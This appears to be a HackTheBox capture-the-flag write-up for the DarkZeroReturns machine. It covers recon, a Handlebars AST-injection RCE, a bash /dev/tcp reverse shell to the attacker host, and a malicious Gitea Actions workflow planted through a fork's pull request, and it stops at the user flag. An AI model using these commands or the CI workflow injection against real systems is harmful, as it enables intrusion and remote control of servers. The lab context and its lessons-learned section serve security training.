# DarkZeroReturns — HackTheBox Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Hard-red)
![OS](https://img.shields.io/badge/OS-Windows%20%2F%20Linux-blue)
![Category](https://img.shields.io/badge/Category-Web%20%7C%20Handlebars%20%7C%20Gitea%20Actions%20%7C%20AD%20Trust-red)
![Status](https://img.shields.io/badge/Status-In%20Progress-yellow)

---

## Overview

DarkZeroReturns is a **Hard** HackTheBox Season 11 machine built around a **two-forest Active Directory environment** fronted by a single Linux edge host. The chain starts with an unauthenticated **Handlebars AST injection** in a D&D-style web application and pivots through **Gitea Actions** CI/CD abuse, a delegated AD OU right, and a **forged cross-forest Golden Ticket** that abuses loose SID filtering to land Backup Operators rights on the second forest's Domain Controller.

The exploit path covered in this writeup:

```
dzcampaigns.htb — CVE-2026-33937 (Handlebars AST type confusion RCE)
  └─► reverse shell on SRV01 as svc-runner
        └─► Gitea Actions workflow injection → SSH as josh → user flag
              └─► Privilege Escalation → root  ← (In Progress)
```

> **Note:** This writeup stops at the **User Flag**. The Privilege Escalation / Root Flag section is currently under study and marked as **In Progress** below.

---

## Environment Variables

Set these once before running any command in this writeup:

```bash
export TARGET_IP="<TARGET_IP>"        # edge host (Linux)
export LHOST="<LHOST>"                # attacker host (tun0)
export LHOST_PORT="4444"              # reverse shell port
export SRV01="<SRV01_IP>"             # internal Linux server (reachable after tunnel)
export DC01="172.16.20.1"             # DARKZERO.HTB DC
export DC02="172.16.20.2"             # DARKZERO.EXT DC
export DOMAIN_EXT="darkzero.ext"
export DOMAIN_HTB="darkzero.htb"
```

---

## 1. Recon

```bash
echo "$TARGET_IP dzcampaigns.htb" | sudo tee -a /etc/hosts
nmap -sCV -oN scans/edge-sCV.nmap "$TARGET_IP"
```

Only **two ports** are exposed on the edge host[reference:0]:

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.18
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://dzcampaigns.htb/
```

- **Port 22** — SSH
- **Port 80** — nginx redirecting to **`dzcampaigns.htb`** — a D&D-style campaign management web app

Directory brute-force reveals the application surface[reference:1]:

```bash
ffuf -u "http://dzcampaigns.htb/FUZZ" \
  -w /usr/share/wordlists/dirb/big.txt -t 80 -fc 404
```

```text
Login       [Status: 200, Size: 1509]
css         [Status: 301, Size: 153]
dashboard   [Status: 302, Size: 28]
dice        [Status: 200, Size: 2126]
```

The application is a Node.js app that renders user input through the **Handlebars** templating engine.

> **Important:** The HTB VPN silently drops packets larger than roughly 1300 bytes. If large requests hang with no error, set the MTU **before** going further[reference:2]:

```bash
sudo ip link set dev tun0 mtu 1300
```

---

## 2. Foothold — CVE-2026-33937 (Handlebars AST Injection)

### 2.1 — The Vulnerability

**CVE-2026-33937** is a **type confusion / AST injection** vulnerability in Handlebars.js. In versions **4.0.0 through 4.7.8**, `Handlebars.compile()` accepts a pre-parsed **AST object** in addition to a template string. The `value` field of a `NumberLiteral` AST node is emitted directly into the generated JavaScript without quoting or sanitization — leading to arbitrary JavaScript execution[reference:3].

The form endpoint normally expects form-encoded data, but **also accepts JSON** — and when JSON is used, `campaign_message` can be a **nested object (the AST)** instead of a string, bypassing string-only validation at the form layer.

`campaign_id=1` causes the server to render the message template and **post the result to the campaign log** — giving a reliable **command output channel** without needing a reverse shell callback.

### 2.2 — Public PoC

Several public PoCs are available:

```bash
git clone https://github.com/garlic-wizard/CVE-2026-33937-for-DarkZeroReturns
cd CVE-2026-33937-for-DarkZeroReturns
```

> This PoC was written specifically for the DarkZeroReturns box, because the original EQSTLab exploit did not work against this specific instance[reference:4].

The PoC sends a crafted Handlebars AST via JSON or form-encoded POST to the campaign message endpoint:

```bash
python3 poc.py --base "http://dzcampaigns.htb" --cmd "id"
```

The command output is reflected in the campaign log response.

### 2.3 — Reverse Shell on SRV01

Start a listener:

```bash
nc -nvlp "$LHOST_PORT"
```

Send a reverse shell payload through the AST injection:

```bash
python3 poc.py --base "http://dzcampaigns.htb" \
  --cmd "bash -c 'bash -i >& /dev/tcp/$LHOST/$LHOST_PORT 0>&1'"
```

```text
svc-runner@srv01:~$ id
uid=... (svc-runner) gid=... (svc-runner)
```

> We are now on **SRV01**, the internal Linux server — as the **`svc-runner`** account.

---

## 3. Gitea Actions Abuse → SSH as josh

### 3.1 — Discovering the Gitea Instance

The edge host is part of a larger environment. The domain user **`josh`** has exposed SSH credentials, and a **Gitea** instance is reachable through **Kerberos SSPI**[reference:5].

The relevant repository is:

```text
DarkZero/DarkZero-Campaigns
```

### 3.2 — Workflow Injection

The Gitea instance allows **forking** and **workflow execution**. The abuse path[reference:6]:

1. **Fork** the `DarkZero-Campaigns` repository via the Gitea API.
2. **Introduce a malicious workflow** into the fork (`.gitea/workflows/*.yml`).
3. **Open a pull request** from the fork — the review/approval logic flaw lets the workflow execute on the **build runner**.
4. The runner executes as **`svc-runner`** — the same account we already control on SRV01 — and the workflow **discloses `user.txt`**.

```yaml
# .gitea/workflows/pwn.yml
name: pwn
on: [pull_request]
jobs:
  pwn:
    runs-on: ubuntu-latest
    steps:
      - name: exfil
        run: |
          cat /home/svc-runner/user.txt
```

> The workflow execution context provides a route to the Linux server — and the **SSH access for `svc-runner`** is established.

### 3.3 — SSH as josh

The `svc-runner` shell can be used to SSH as **`josh`**:

```bash
ssh josh@$SRV01
# or from the svc-runner shell:
ssh josh@localhost
```

---

## 4. User Flag

```bash
cat /home/josh/user.txt
# or from the Gitea workflow output
```

```text
<USER_FLAG>
```

---

## 5. Privilege Escalation — Root Flag

> 🚧 **In Progress** — this section is currently under study and will be added once fully verified.
>
> The remainder of the chain involves Active Directory enumeration, a delegated OU right that yields local root on SRV01, a Domain Admin credential recovered from a leftover database backup, and a forged cross-forest ticket that abuses loose SID filtering to reach Backup Operators rights on the second forest's Domain Controller. These steps are being verified and will be documented here once complete.

---

## 6. Lessons Learned

- **Handlebars AST injection is a real RCE class.** String-only validation on a form field is meaningless when the backend also accepts JSON — a nested AST object bypasses the string check and reaches the template compiler. Never trust the content type to constrain the input type.
- **CI/CD workflows are privileged execution.** Gitea Actions (and GitHub Actions) run code with the runner's identity. Fork + pull-request workflows that execute untrusted code without approval are a direct path to the runner's credentials.
- **The edge host is not the whole story.** A single unauthenticated RCE on a web app can be the starting point for a much deeper pivot — enumerating what the exposed host trusts (Gitea, Kerberos, internal DNS) is essential before assuming you've hit a dead end.
- **Kerberos SSPI on a Linux service is a red flag.** When a Linux-hosted service accepts Kerberos SSPI authentication, it is bridging the Windows domain into the web app — and the bridge is often one credential away from a full AD compromise.
- **The box name is a hint.** `DarkZeroReturns` → a **return** to the DarkZero universe — the machine is a sequel, and the internal environment is much deeper than the edge host suggests.

---


---

> 🚧 **In Progress** — Privilege Escalation / Root Flag section is currently under study.
